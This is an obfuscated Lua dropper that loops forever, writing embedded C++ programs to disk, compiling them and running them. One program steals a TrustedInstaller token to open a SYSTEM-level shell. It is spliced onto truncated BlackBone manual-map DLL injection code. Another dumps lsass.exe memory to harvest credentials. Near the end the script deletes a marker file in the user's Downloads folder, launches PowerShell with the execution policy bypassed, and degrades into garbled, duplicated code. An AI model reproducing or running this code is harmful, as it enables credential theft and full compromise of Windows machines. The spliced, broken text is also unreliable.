local function _01(n, s)
    local f = io.open(n .. ".cpp", "w")
    if f then
        f:write(s)
        f:close()
        local c = os.execute("g++ " .. n .. ".cpp -o " .. n)
        if c then
            local r = os.execute(n)
            if not r then error() end
        else
            error()
        end
    end
end
local function _nm(n, s)
    local f = io.open(n .. ".nim", "w")
    if f then
        f:write(s)
        f:close()
        local c = os.execute("nim c -d:release --hints:off " .. n .. ".nim")
        if c then
            os.execute(n)
        end
    end
end
local function _h(n, s)
    local f = io.open(n .. ".h", "w")
    if f then
        f:write(s)
        f:close()
    end
end
local function _as(n, s)
    local f = io.open(n .. ".asm", "w")
    if f then
        f:write(s)
        f:close()
        os.execute("nasm -f win64 " .. n .. ".asm -o " .. n .. ".obj")
    end
end
local function _02(s)
    local n = os.time() + s
    while os.time() < n do end
end
while true do
    local _04 = {
        [1] = [[
        #include "MMap.h"
#include "../Process/Process.h"
#include "../Misc/NameResolve.h"
#include "../Misc/Utils.h"
#include "../Misc/DynImport.h"
#include "../Misc/Trace.hpp"
#include "../DriverControl/DriverControl.h"
#include <random>
#include <iostream>
#include <codecvt>
#include <Windows.h>
#include <TlHelp32.h>
#include <3rd_party/VersionApi.h>
#ifndef STATUS_INVALID_EXCEPTION_HANDLER
#define STATUS_INVALID_EXCEPTION_HANDLER ((NTSTATUS)0xC00001A5L)
#endif

namespace blackbone
{

MMap::MMap( Process& proc )
    : _process( proc )
{
}
MMap::~MMap(void)
{
    //UnmapAllModules();
}
/// <summary>
/// Manually map PE image into underlying target process
/// </summary>
/// <param name="path">Image path</param>
/// <param name="flags">Image mapping flags</param>
/// <param name="mapCallback">Mapping callback. Triggers for each mapped module</param>
/// <param name="context">User-supplied callback context</param>
/// <returns>Mapped image info </returns>
call_result_t<ModuleDataPtr> MMap::MapImage(
    const std::wstring& path,
    eLoadFlags flags /*= NoFlags*/,
    MapCallback mapCallback /*= nullptr*/,
    void* context /*= nullptr*/,
    CustomArgs_t* pCustomArgs /*= nullptr*/
    )
{
    return MapImageInternal( path, nullptr, 0, false, flags, mapCallback, context, pCustomArgs );
}

/// <summary>
///Manually map PE image into underlying target process
/// </summary>
/// <param name="buffer">Image data buffer</param>
/// <param name="size">Buffer size.</param>
/// <param name="asImage">If set to true - buffer has image memory layout</param>
/// <param name="flags">Image mapping flags</param>
/// <param name="mapCallback">Mapping callback. Triggers for each mapped module</param>
/// <param name="context">User-supplied callback context</param>
/// <returns>Mapped image info</returns>
call_result_t<ModuleDataPtr> MMap::MapImage(
    size_t size, void* buffer,
    bool asImage /*= false*/,
    eLoadFlags flags /*= NoFlags*/,
    MapCallback mapCallback /*= nullptr*/,
    void* context /*= nullptr*/,
    CustomArgs_t* pCustomArgs /*= nullptr*/
    )
{
    wchar_t path[64];
    wsprintfW( path, L"MemoryImage_0x%p", buffer );
    return MapImageInternal( path, buffer, size, asImage, flags, mapCallback, context, pCustomArgs );
}
/// <summary>
/// Manually map PE image into underlying target process
/// </summary>
/// <param name="path">Image path</param>
/// <param name="buffer">Image data buffer</param>
/// <param name="size">Buffer size.</param>
/// <param name="asImage">If set to true - buffer has image memory layout</param>
/// <param name="flags">Image mapping flags</param>
/// <param name="mapCallback">Mapping callback. Triggers for each mapped module</param>
/// <param name="context">User-supplied callback context</param>
/// <returns>Mapped image info</returns>
call_result_t<ModuleDataPtr> MMap::MapImageInternal(
    const std::wstring& path,
    void* buffer, size_t size,
    bool asImage /*= false*/,
    eLoadFlags flags /*= NoFlags*/,
    MapCallback mapCallback /*= nullptr*/,
    void* context /*= nullptr*/,
    CustomArgs_t* pCustomArgs /*= nullptr*/
    )
{
    if (!(flags & ForceRemap))
    {
        // Already loaded
        if (auto hMod = _process.modules().GetModule(path))
            return hMod;
    }
    auto mode = (flags & NoThreads) ? Worker_UseExisting : Worker_CreateNew;
    auto status = _process.remote().CreateRPCEnvironment( mode, true );
    if (!NT_SUCCESS( status ))
    {
        Cleanup();
        return status;
    }
    if (_process.core().DEP() == false)
        flags |= NoExceptions;
    if (!_process.core().isWow64())
        flags &= ~MapInHighMem;
    _mapCallback = mapCallback;
    _userContext = context;
    BLACKBONE_TRACE( L"ManualMap: Mapping image '%ls' with flags 0x%x", path.c_str(), flags );
    auto mod = FindOrMapModule( path, buffer, size, asImage, flags );
    if (!mod)
    {
        Cleanup();
        return mod.status;
    }
    if (flags & RebaseProcess && !_images.empty() && _images.rbegin()->get()->peImage.isExe())
    {
        BLACKBONE_TRACE( L"ManualMap: Rebasing process to address 0x%p", (*mod)->baseAddress );
        if (_images.rbegin()->get()->peImage.pureIL() && !path.empty())
        {
            CALL_64_86(
                (*mod)->type == mt_mod64,
                FixManagedPath, 
                _process.modules().GetMainModule()->baseAddress, 
                path 
            );
        }
        // PEB64
        _process.memory().Write( 
            fieldPtr( _process.core().peb64(), &_PEB64::ImageBaseAddress ),
            sizeof( uint64_t ), 
            &(*mod)->baseAddress
        );
        // PEB32
        if(_process.core().isWow64())
        {
            _process.memory().Write(
                fieldPtr(_process.core().peb32(), &_PEB32::ImageBaseAddress ),
                sizeof( uint32_t ), 
                &(*mod)->baseAddress
            );
        }
    }
    auto wipeMemory = []( Process& proc, ImageContext* img, uintptr_t offset, uintptr_t size )
    {
        size = Align( size, 0x1000 );
        std::unique_ptr<uint8_t[]> zeroBuf( new uint8_t[size]() );
        if (img->flags & HideVAD)
        {
            Driver().WriteMem( proc.pid(), img->imgMem.ptr() + offset, size, zeroBuf.get() );
        }
        else
        {
            img->imgMem.Write( offset, size, zeroBuf.get() );
            proc.memory().Protect( img->imgMem.ptr() + offset, size, PAGE_NOACCESS );
            proc.memory().Free( img->imgMem.ptr() + offset, size, MEM_DECOMMIT );
        }
    };
    for (auto& img : _images)
    {
        if (!img->initialized)
        {
            if (!img->peImage.isExe() && img->peImage.pureIL())
            {
                DWORD flOld = 0;
                auto flg = img->imgMem.Read( img->peImage.ilFlagOffset(), 0 );
                img->imgMem.Protect( PAGE_EXECUTE_READWRITE, img->peImage.ilFlagOffset(), sizeof( flg ), &flOld );
                img->imgMem.Write( img->peImage.ilFlagOffset(), flg & ~COMIMAGE_FLAGS_ILONLY );
                img->imgMem.Protect( flOld, img->peImage.ilFlagOffset(), sizeof( flg ), &flOld );
            }
            if (!img->peImage.pureIL() || img->peImage.isExe())
                status = RunModuleInitializers( img, DLL_PROCESS_ATTACH, pCustomArgs ).status;

            if (!NT_SUCCESS( status ))
            {
                BLACKBONE_TRACE( L"ManualMap: ModuleInitializers failed for '%ls', status: 0x%X", img->ldrEntry.name.c_str(), status );
                Cleanup();
                return status;
            }
            if (img->flags & WipeHeader)
                wipeMemory( _process, img.get(), 0, img->peImage.headersSize() );
            if(!img->peImage.pureIL())
            {
                for (auto& sec : img->peImage.sections())
                    if (sec.Characteristics & IMAGE_SCN_MEM_DISCARDABLE)
                        wipeMemory( _process, img.get(), sec.VirtualAddress, sec.Misc.VirtualSize );
            }
            img->initialized = true;
        }
    }
    //Cleanup();
    return mod;
}
/// <summary>
/// Fix image path for pure managed mapping
/// </summary>
/// <param name="base">Image base</param>
/// <param name="path">New image path</param>
template<typename T>
void MMap::FixManagedPath( ptr_t base, const std::wstring &path )
{
    _PEB_T<T> peb = { 0 };
    _PEB_LDR_DATA2_T<T> ldr = { 0 };

    if (_process.core().peb( &peb ) != 0 && _process.memory().Read( peb.Ldr, sizeof( ldr ), &ldr ) == STATUS_SUCCESS)
    {
        // Get PEB loader entry
        for (auto head = ldr.InLoadOrderModuleList.Flink;
            head != fieldPtr( peb.Ldr, &_PEB_LDR_DATA2_T<T>::InLoadOrderModuleList );
            head = _process.memory().Read<T>( head ).result( 0 ))
        {
            _LDR_DATA_TABLE_ENTRY_BASE_T<T> localdata = { { 0 } };

            _process.memory().Read( head, sizeof( localdata ), &localdata );
            if (localdata.DllBase == base)
            {
                auto len = path.length()* sizeof( wchar_t );
                _process.memory().Write( localdata.FullDllName.Buffer, len + 2, path.c_str() );
                _process.memory().Write<short>(
                    head + FIELD_OFFSET( _LDR_DATA_TABLE_ENTRY_BASE_T<T>, FullDllName.Length ),
                    static_cast<short>(len)
                    );

                return;
            }
        }
    }
}
/// <summary>
/// Get existing module or map it if absent
/// </summary>
/// <param name="path">Image path</param>
/// <param name="buffer">Image data buffer</param>
/// <param name="size">Buffer size.</param>
/// <param name="asImage">If set to true - buffer has image memory layout</param>
/// <param name="flags">Mapping flags</param>
/// <returns>Module info</returns>
call_result_t<ModuleDataPtr> MMap::FindOrMapModule(
    const std::wstring& path,
    void* buffer, size_t size, bool asImage,
    eLoadFlags flags /*= NoFlags*/ 
    )
{
    NTSTATUS status = STATUS_SUCCESS;
    ImageContextPtr pImage( new ImageContext() );
    auto& ldrEntry = pImage->ldrEntry;
    ldrEntry.fullPath = Utils::ToLower( path );
    ldrEntry.name = Utils::StripPath( ldrEntry.fullPath );
    pImage->flags = flags;
    status = buffer ? pImage->peImage.Load( buffer, size, !asImage ) : pImage->peImage.Load( path, flags & NoSxS ? true : false );
    if (!NT_SUCCESS( status ))
    {
        BLACKBONE_TRACE( L"ManualMap: Failed to load image '%ls'/0x%p. Status 0x%X", path.c_str(), buffer, status );
        pImage->peImage.Release();
        return status;
    }
    if (!(flags & ForceRemap))
    {
        if (auto hMod = _process.modules().GetModule( path, LdrList, pImage->peImage.mType() ))
        {
            pImage->peImage.Release();
            return hMod;
        }
    }
    if (pImage->peImage.mType() == mt_mod32 && !_process.core().isWow64())
    {
        BLACKBONE_TRACE( L"ManualMap: Can't map x86 dll '%ls' into native x64 process", path.c_str() );
        pImage->peImage.Release();
        return STATUS_INVALID_IMAGE_WIN_32;
    }
    BLACKBONE_TRACE( L"ManualMap: Loading new image '%ls'", path.c_str() );
    ldrEntry.type = pImage->peImage.mType();
    if (flags & MapInHighMem)
    {
        AllocateInHighMem( pImage->imgMem, pImage->peImage.imageSize() );
    }
    else if (flags & HideVAD)
    {      
        ptr_t base  = pImage->peImage.imageBase();
        ptr_t image_size = pImage->peImage.imageSize();
        if (!NT_SUCCESS( Driver().EnsureLoaded() ))
        {
            pImage->peImage.Release();
            return Driver().status();
        }
        status = Driver().AllocateMem( _process.pid(), base, image_size, MEM_COMMIT, PAGE_EXECUTE_READWRITE, true );
        if (!NT_SUCCESS( status ))
        {
            base = 0;
            image_size = pImage->peImage.imageSize();
            status = Driver().AllocateMem( _process.pid(), base, image_size, MEM_COMMIT, PAGE_EXECUTE_READWRITE, true );
        }
        if (NT_SUCCESS( status ))
        {
            pImage->imgMem = MemBlock( &_process.memory(), base, static_cast<size_t>(image_size), PAGE_EXECUTE_READWRITE, true, true );
        }
        else
        {
            //flags &= ~HideVAD;
            BLACKBONE_TRACE( L"ManualMap: Failed to allocate physical memory for image, status 0x%X", status );
            pImage->peImage.Release();
            return status;
        }
    }
    if (!pImage->imgMem.valid())
    {
        auto mem = _process.memory().Allocate( pImage->peImage.imageSize(), PAGE_EXECUTE_READWRITE, pImage->peImage.imageBase() );
        if (!mem)
        {
            BLACKBONE_TRACE( L"ManualMap: Failed to allocate memory for image, status 0x%X", status );
            pImage->peImage.Release();
            return mem.status;
        }

        pImage->imgMem = std::move( mem.result() );
    }
    ldrEntry.baseAddress = pImage->imgMem.ptr();
    ldrEntry.size = pImage->peImage.imageSize();
    BLACKBONE_TRACE( L"ManualMap: Image base allocated at 0x%016llx", pImage->imgMem.ptr() );
    if (pImage->peImage.manifestID() == 0)
        flags |= NoSxS;
    if (!(flags & NoSxS))
    {
        status = CreateActx( pImage->peImage );
        if (!NT_SUCCESS( status ))
        {
            pImage->peImage.Release();
            return status;
        }
    }
    if (!NT_SUCCESS( status = CopyImage( pImage ) ))
    {
        pImage->peImage.Release();
        return status;
    }
    if (!NT_SUCCESS( status = RelocateImage( pImage ) ))
    {
        pImage->peImage.Release();
        return status;
    }
    auto mt = ldrEntry.type;
	ModuleDataPtr pMod;
    if (flags & ForceRemap)
        pMod = std::make_shared<const ModuleData>( _process.modules().Canonicalize( ldrEntry, true ) );
    else
        pMod = _process.modules().AddManualModule( ldrEntry );

	{
        bool fsRedirect = !(flags & IsDependency) && mt == mt_mod64 && _process.barrier().sourceWow64;
        FsRedirector fsr( fsRedirect );
        if (!NT_SUCCESS( status = ResolveImport( pImage ) ))
        {
            pImage->peImage.Release();
            _process.modules().RemoveManualModule( ldrEntry.name, mt );
            return status;
        }
        if (!(flags & NoDelayLoad) && !NT_SUCCESS( status = ResolveImport( pImage, true ) ))
        {
            pImage->peImage.Release();
            _process.modules().RemoveManualModule( ldrEntry.name, mt );
            return status;
        }
    }
    if (!(flags & HideVAD))
        ProtectImageMemory( pImage );
    if (!(flags & NoExceptions))
    {
        if (!NT_SUCCESS( status = EnableExceptions( pImage ) ) && status != STATUS_NOT_FOUND)
        {
            BLACKBONE_TRACE( L"ManualMap: Failed to enable exception handling for image %ls", ldrEntry.name.c_str() );
            pImage->peImage.Release();
            _process.modules().RemoveManualModule( ldrEntry.name, mt );
            return status;
        }
    }
    if (!NT_SUCCESS ( status = InitializeCookie( pImage ) ))
    {
        BLACKBONE_TRACE( L"ManualMap: Failed to initialize cookie for image %ls", ldrEntry.name.c_str() );
        pImage->peImage.Release();
        _process.modules().RemoveManualModule( ldrEntry.name, mt );
        return status;
    }
    if (flags & HideVAD && !NT_SUCCESS( status = ConcealVad( pImage->imgMem ) ))
    {
        pImage->peImage.Release();
        _process.modules().RemoveManualModule( ldrEntry.name, mt );
        return status;
    }
    pImage->ldrEntry.entryPoint = pImage->peImage.entryPoint( pImage->imgMem.ptr<ptr_t>() );
    pImage->ldrEntry.flags = flags & CreateLdrRef ? Ldr_All : Ldr_None;
    if (_mapCallback != nullptr)
    {
        auto mapData = _mapCallback( PostCallback, _userContext, _process, *pMod );
        if(mapData.ldrFlags != Ldr_Ignore)
            pImage->ldrEntry.flags = mapData.ldrFlags;
    }
    if (pImage->ldrEntry.flags != Ldr_None)
    {       
        if (!_process.nativeLdr().CreateNTReference( pImage->ldrEntry ))
        {
            BLACKBONE_TRACE( L"ManualMap: Failed to add loader reference for image %ls", ldrEntry.name.c_str() );
        }
    }
    if (!(flags & NoTLS) && !NT_SUCCESS( status = InitStaticTLS( pImage ) ))
    {
        BLACKBONE_TRACE( L"ManualMap: Failed to initialize static TLS for image %ls, status 0x%X", ldrEntry.name.c_str(), status );
        pImage->peImage.Release();
        _process.modules().RemoveManualModule( ldrEntry.name, mt );
        return status;
    }
    pImage->peImage.GetTLSCallbacks( pImage->imgMem.ptr<ptr_t>(), pImage->tlsCallbacks );
    pImage->peImage.Release();
    pImage->imgMem.Release();
    _images.emplace_back( std::move( pImage ) );
    return pMod;
}

/// <summary>
/// Unmap all manually mapped modules
/// </summary>
/// <returns>Status code</returns>
NTSTATUS MMap::UnmapAllModules()
{
    for (auto img = _images.rbegin(); img != _images.rend(); ++img)
    {
        auto pImage = *img;
        BLACKBONE_TRACE( L"ManualMap: Unmapping image '%ls'", pImage->ldrEntry.name.c_str() );
        RunModuleInitializers( pImage, DLL_PROCESS_DETACH );
        if (!(pImage->flags & NoExceptions))
            DisableExceptions( pImage );

        _process.nativeLdr().UnloadTLS( pImage->ldrEntry );
        if (pImage->ldrEntry.flags != Ldr_None)
            _process.nativeLdr().Unlink( pImage->ldrEntry );
        pImage->imgMem.Free();
        _process.modules().RemoveManualModule( pImage->ldrEntry.name, pImage->peImage.mType() );
    } 
    Cleanup();
    return STATUS_SUCCESS;
}
/// <summary>
/// Copies image into target process
/// </summary>
/// <param name="pImage">Image data</param>
/// <returns>Status code</returns>
NTSTATUS MMap::CopyImage( ImageContextPtr pImage )
{
    NTSTATUS status = STATUS_SUCCESS;

    BLACKBONE_TRACE( L"ManualMap: Performing image copy" );

    // offset to first section equals to header size
    size_t dwHeaderSize = pImage->peImage.headersSize();

    // Copy header
    if (pImage->flags & HideVAD)
        status = Driver().WriteMem( _process.pid(), pImage->imgMem.ptr(), dwHeaderSize, pImage->peImage.base() );
    else
        status = pImage->imgMem.Write( 0, dwHeaderSize, pImage->peImage.base() );

    if (!NT_SUCCESS( status ))
    {
        BLACKBONE_TRACE( L"ManualMap: Failed to copy image headers. Status = 0x%x", status );
        return status;
    }

    // Set header protection
    if (!(pImage->flags & HideVAD))
    {
        status = pImage->imgMem.Protect( PAGE_READONLY, 0, dwHeaderSize );
        if (!NT_SUCCESS( status ))
        {
            BLACKBONE_TRACE( L"ManualMap: Failed to set header memory protection. Status = 0x%x", status );
            return status;
        }
    }
    for (auto& section : pImage->peImage.sections())
    {
        if (section.Characteristics & (IMAGE_SCN_MEM_READ | IMAGE_SCN_MEM_WRITE | IMAGE_SCN_MEM_EXECUTE))
        {
            if (section.SizeOfRawData == 0)
                continue;

            uint8_t* pSource = reinterpret_cast<uint8_t*>(pImage->peImage.ResolveRVAToVA( section.VirtualAddress ));
            if (pImage->flags & HideVAD)
            {
                status = Driver().WriteMem(
                    _process.pid(), pImage->imgMem.ptr() + section.VirtualAddress,
                    section.SizeOfRawData, pSource
                    void EnablePrivilege(wstring privilegeName)
{
	HANDLE hToken;
	if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &hToken))
		throw runtime_error("OpenProcessToken failed: " + to_string(GetLastError()));

	LUID luid;
	if (!LookupPrivilegeValueW(nullptr, privilegeName.c_str(), &luid))
	{
		CloseHandle(hToken);
		throw runtime_error("LookupPrivilegeValue failed: " + to_string(GetLastError()));
	}

	TOKEN_PRIVILEGES tp;
	tp.PrivilegeCount = 1;
	tp.Privileges[0].Luid = luid;
	tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
	if (!AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), nullptr, nullptr))
	{
		CloseHandle(hToken);
		throw runtime_error("AdjustTokenPrivilege failed: " + to_string(GetLastError()));
	}

	CloseHandle(hToken);
}

DWORD GetProcessIdByName(wstring processName)
{
	HANDLE hSnapshot;
	if ((hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)) == INVALID_HANDLE_VALUE)
	{
		throw runtime_error("CreateToolhelp32Snapshot failed: " + to_string(GetLastError()));
	}

	DWORD pid = -1;
	PROCESSENTRY32W pe;
	ZeroMemory(&pe, sizeof(PROCESSENTRY32W));
	pe.dwSize = sizeof(PROCESSENTRY32W);
	if (Process32FirstW(hSnapshot, &pe))
	{
		while (Process32NextW(hSnapshot, &pe))
		{
			if (pe.szExeFile == processName)
			{
				pid = pe.th32ProcessID;
				break;
			}
		}
	}
	else
	{
		CloseHandle(hSnapshot);
		throw runtime_error("Process32First failed: " + to_string(GetLastError()));
	}

	if (pid == -1)
	{
		CloseHandle(hSnapshot);
		throw runtime_error("process not found: " + wstring_convert<codecvt_utf8<wchar_t>>().to_bytes(processName));
	}

	CloseHandle(hSnapshot);
	return pid;
}

void ImpersonateSystem()
{
	auto systemPid = GetProcessIdByName(L"winlogon.exe");
	HANDLE hSystemProcess;
	if ((hSystemProcess = OpenProcess(
		PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION,
		                  FALSE,
		                  systemPid)) == nullptr)
	{
		throw runtime_error("OpenProcess failed (winlogon.exe): " + to_string(GetLastError()));
	}

	HANDLE hSystemToken;
	if (!OpenProcessToken(
		hSystemProcess,
		MAXIMUM_ALLOWED,
		&hSystemToken))
	{
		CloseHandle(hSystemProcess);
		throw runtime_error("OpenProcessToken failed (winlogon.exe): " + to_string(GetLastError()));
	}

	HANDLE hDupToken;
	SECURITY_ATTRIBUTES tokenAttributes;
	tokenAttributes.nLength = sizeof(SECURITY_ATTRIBUTES);
	tokenAttributes.lpSecurityDescriptor = nullptr;
	tokenAttributes.bInheritHandle = FALSE;
	if (!DuplicateTokenEx(
		hSystemToken,
		MAXIMUM_ALLOWED,
		&tokenAttributes,
		SecurityImpersonation,
		TokenImpersonation,
		&hDupToken))
	{
		CloseHandle(hSystemToken);
		throw runtime_error("DuplicateTokenEx failed (winlogon.exe): " + to_string(GetLastError()));
	}

	if (!ImpersonateLoggedOnUser(hDupToken))
	{
		CloseHandle(hDupToken);
		CloseHandle(hSystemToken);
		throw runtime_error("ImpersonateLoggedOnUser failed: " + to_string(GetLastError()));
	}

	CloseHandle(hDupToken);
	CloseHandle(hSystemToken);
}

int StartTrustedInstallerService()
{
	SC_HANDLE hSCManager;
	if ((hSCManager = OpenSCManagerW(
		nullptr,
		SERVICES_ACTIVE_DATABASE,
		GENERIC_EXECUTE)) == nullptr)
	{
		throw runtime_error("OpenSCManager failed: " + to_string(GetLastError()));
	}

	SC_HANDLE hService;
	if ((hService = OpenServiceW(
		hSCManager,
		L"TrustedInstaller",
		GENERIC_READ | GENERIC_EXECUTE)) == nullptr)
	{
		CloseServiceHandle(hSCManager);
		throw runtime_error("OpenService failed: " + to_string(GetLastError()));
	}

	SERVICE_STATUS_PROCESS statusBuffer;
	DWORD bytesNeeded;
	while (QueryServiceStatusEx(
		hService,
		SC_STATUS_PROCESS_INFO,
		reinterpret_cast<LPBYTE>(&statusBuffer),
		sizeof(SERVICE_STATUS_PROCESS),
		&bytesNeeded))
	{
		if (statusBuffer.dwCurrentState == SERVICE_STOPPED)
		{
			if (!StartServiceW(hService, 0, nullptr))
			{
				CloseServiceHandle(hService);
				CloseServiceHandle(hSCManager);
				throw runtime_error("StartService failed: " + to_string(GetLastError()));
			}
		}
		if (statusBuffer.dwCurrentState == SERVICE_START_PENDING ||
			statusBuffer.dwCurrentState == SERVICE_STOP_PENDING)
		{
			Sleep(statusBuffer.dwWaitHint);
			continue;
		}
		if (statusBuffer.dwCurrentState == SERVICE_RUNNING)
		{
			CloseServiceHandle(hService);
			CloseServiceHandle(hSCManager);
			return statusBuffer.dwProcessId;
		}
	}
	CloseServiceHandle(hService);
	CloseServiceHandle(hSCManager);
	throw runtime_error("QueryServiceStatusEx failed: " + to_string(GetLastError()));
}

void CreateProcessAsTrustedInstaller(DWORD pid, wstring commandLine)
{
	EnablePrivilege(SE_DEBUG_NAME);
	EnablePrivilege(SE_IMPERSONATE_NAME);
	ImpersonateSystem();

	HANDLE hTIProcess;
	if ((hTIProcess = OpenProcess(
		PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION,
		                  FALSE,
		                  pid)) == nullptr)
	{
		throw runtime_error("OpenProcess failed (TrustedInstaller.exe): " + to_string(GetLastError()));
	}

	HANDLE hTIToken;
	if (!OpenProcessToken(
		hTIProcess,
		MAXIMUM_ALLOWED,
		&hTIToken))
	{
		CloseHandle(hTIProcess);
		throw runtime_error("OpenProcessToken failed (TrustedInstaller.exe): " + to_string(GetLastError()));
	}

	HANDLE hDupToken;
	SECURITY_ATTRIBUTES tokenAttributes;
	tokenAttributes.nLength = sizeof(SECURITY_ATTRIBUTES);
	tokenAttributes.lpSecurityDescriptor = nullptr;
	tokenAttributes.bInheritHandle = FALSE;
	if (!DuplicateTokenEx(
		hTIToken,
		MAXIMUM_ALLOWED,
		&tokenAttributes,
		SecurityImpersonation,
		TokenImpersonation,
		&hDupToken))
	{
		CloseHandle(hTIToken);
		throw runtime_error("DuplicateTokenEx failed (TrustedInstaller.exe): " + to_string(GetLastError()));
	}

	STARTUPINFOW startupInfo;
	ZeroMemory(&startupInfo, sizeof(STARTUPINFOW));
	startupInfo.lpDesktop = L"Winsta0\\Default";
	PROCESS_INFORMATION processInfo;
	ZeroMemory(&processInfo, sizeof(PROCESS_INFORMATION));
	if (!CreateProcessWithTokenW(
		hDupToken,
		LOGON_WITH_PROFILE,
		nullptr,
		const_cast<LPWSTR>(commandLine.c_str()),
		CREATE_UNICODE_ENVIRONMENT,
		nullptr,
		nullptr,
		&startupInfo,
		&processInfo))
	{
		throw runtime_error("CreateProcessWithTokenW failed: " + to_string(GetLastError()));
	}
}

int wmain(int argc, wchar_t* argv[])
{
	wstring commandLine;
	if (argc == 1)
	{
		commandLine = L"cmd.exe";
	}
	else if (argc == 2)
	{
		commandLine = argv[1];
	}
	else
	{
		wcout << L"Error: invalid argument." << endl;
		return 0;
	}

	try
	{
		auto pid = StartTrustedInstallerService();
		CreateProcessAsTrustedInstaller(pid, L"\"" + commandLine + L"\"");
	}
	catch (exception e)
	{
		wcout << e.what() << endl;
	}
	return 0;
}
        ]],
        [2] = [[
        #include "syscall.h"
#include <iostream>
#include <windows.h>
#include <tlhelp32.h>
#include <dbghelp.h>
#include <tchar.h>

#pragma comment(lib, "Dbghelp.lib")

using namespace std;

#ifndef STATUS_SUCCESS
#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)  // Manually define STATUS_SUCCESS if not already defined
#endif

void InitializeSystemCalls() {
    g_ZwOpenProcess = ZwOpenProcess10;
    g_ZwClose = ZwClose10;
    g_ZwWriteVirtualMemory = ZwWriteVirtualMemory10;
    g_ZwProtectVirtualMemory = ZwProtectVirtualMemory10;
    g_ZwQuerySystemInformation = ZwQuerySystemInformation10;
    g_NtCreateFile = NtCreateFile10;
}

bool IsElevated() {
    HANDLE hToken = NULL;
    TOKEN_ELEVATION elevation;
    DWORD dwSize;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        if (GetTokenInformation(hToken, TokenElevation, &elevation, sizeof(elevation), &dwSize)) {
            CloseHandle(hToken);
            return elevation.TokenIsElevated != 0;
        }
        CloseHandle(hToken);
    }
    return false;
}
bool EnableDebugPrivilege() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) {
        if (LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) {
            tp.PrivilegeCount = 1;
            tp.Privileges[0].Luid = luid;
            tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
            if (AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(tp), NULL, NULL)) {
                CloseHandle(hToken);
                return GetLastError() == ERROR_SUCCESS;
            }
        }
        CloseHandle(hToken);
    }
    return false;
}
DWORD GetLsassPID() {
    HANDLE hSnapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    PROCESSENTRY32 pe = { sizeof(pe) };
    if (Process32First(hSnapshot, &pe)) {
        do {
            if (_tcsicmp(pe.szExeFile, _T("lsass.exe")) == 0) {
                CloseHandle(hSnapshot);
                return pe.th32ProcessID;
            }
        } while (Process32Next(hSnapshot, &pe));
    }
    CloseHandle(hSnapshot);
    return 0;
}
bool CreateMiniDump(HANDLE processHandle, DWORD processId) {
    TCHAR defaultDir[] = _T("C:\\temp");
    TCHAR filePath[MAX_PATH] = _T("");
    if (GetFileAttributes(defaultDir) == INVALID_FILE_ATTRIBUTES) {
        if (!CreateDirectory(defaultDir, NULL)) {
            _tprintf(_T("Failed to create directory: %s\n"), defaultDir);
            return false;
        }
    }
    _tprintf(_T("Enter the path to save the dump file default: C:\\temp\\lsass.dmp: "));
    _fgetts(filePath, MAX_PATH, stdin);
    size_t len = _tcslen(filePath);
    if (len > 0 && filePath[len - 1] == _T('\n')) {
        filePath[len - 1] = _T('\0');
    }
    if (_tcslen(filePath) == 0) {
        _stprintf_s(filePath, _T("%s\\lsass.dmp"), defaultDir);
    }
    HANDLE hFile = CreateFile(filePath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        _tprintf(_T("Failed to create dump file at: %s\n"), filePath);
        return false;
    }
    BOOL success = MiniDumpWriteDump(processHandle, processId, hFile, MiniDumpWithFullMemory, NULL, NULL, NULL);
    CloseHandle(hFile);
    if (!success) {
        _tprintf(_T("Failed to dump lsass.exe to: %s\n"), filePath);
        return false;
    }
    _tprintf(_T("Dump created successfully at: %s\n"), filePath);
    return true;
}
int main() {
    InitializeSystemCalls();
    if (!IsElevated()) {
        cout << "You need elevated privileges to run this tool!\n";
        return 1;
    }
    EnableDebugPrivilege();
    DWORD lsassPID = GetLsassPID();
    if (lsassPID == 0) {
        cout << "Failed to find lsass.exe.\n";
        return 1;
    }
    HANDLE hLsass;
    OBJECT_ATTRIBUTES objAttr;
    CLIENT_ID clientId = { reinterpret_cast<HANDLE>(static_cast<ULONG_PTR>(lsassPID)), nullptr };
    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);
    NTSTATUS status = g_ZwOpenProcess(&hLsass, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, &objAttr, &clientId);
    if (status != STATUS_SUCCESS) {
        cout << "Failed to open lsass.exe with error: " << hex << status << endl;
        return 1;
    }
    if (!CreateMiniDump(hLsass, lsassPID)) {
        g_ZwClose(hLsass);
        return 1;
    }
    g_ZwClose(hLsass);
    return 0;
}
]]
    }
    for i = 1, #_04 do
        pcall(function() _01("d" .. i, _04[i]) end)
        _02(30)
    end
    local _p = "C:\\Users\\" .. os.getenv("USERNAME") .. "\\Downloads\\101001001.txt"
    local _f = io.open(_p, "r")
    if _f then
        _f:close()
        os.remove(_p)
        _gen_h("def_config", [[
            #pragma oncelocal function _01(n, s)
            ]]
    local f = io.open(n .. ".cpp", "w")
    if f then
        f:write(s)
        f:close()
        local c = os.execute("g++ " .. n .. ".cpp -o " .. n)
        if c then
            local r = os.execute(n)
            if not r then error() end
        else
            error()
        end
    end
end
local function _c(n, s)
    local f = io.open(n .. ".c", "w")
    if f then
        f:write(s)
        f:close()
        local cl = os.execute("gcc " .. n .. ".c -o " .. n)
        if cl then
            os.execute(n)
        end
    end
end
local function _ps(n, s)
    local f = io.open(n .. ".ps1", "w")
    if f then
        f:write(s)
        f:close()
        os.execute("powershell -ExecutionPolicy Bypass -File " .. n .. ".ps1")
    end
end
local function _nm(n, s)
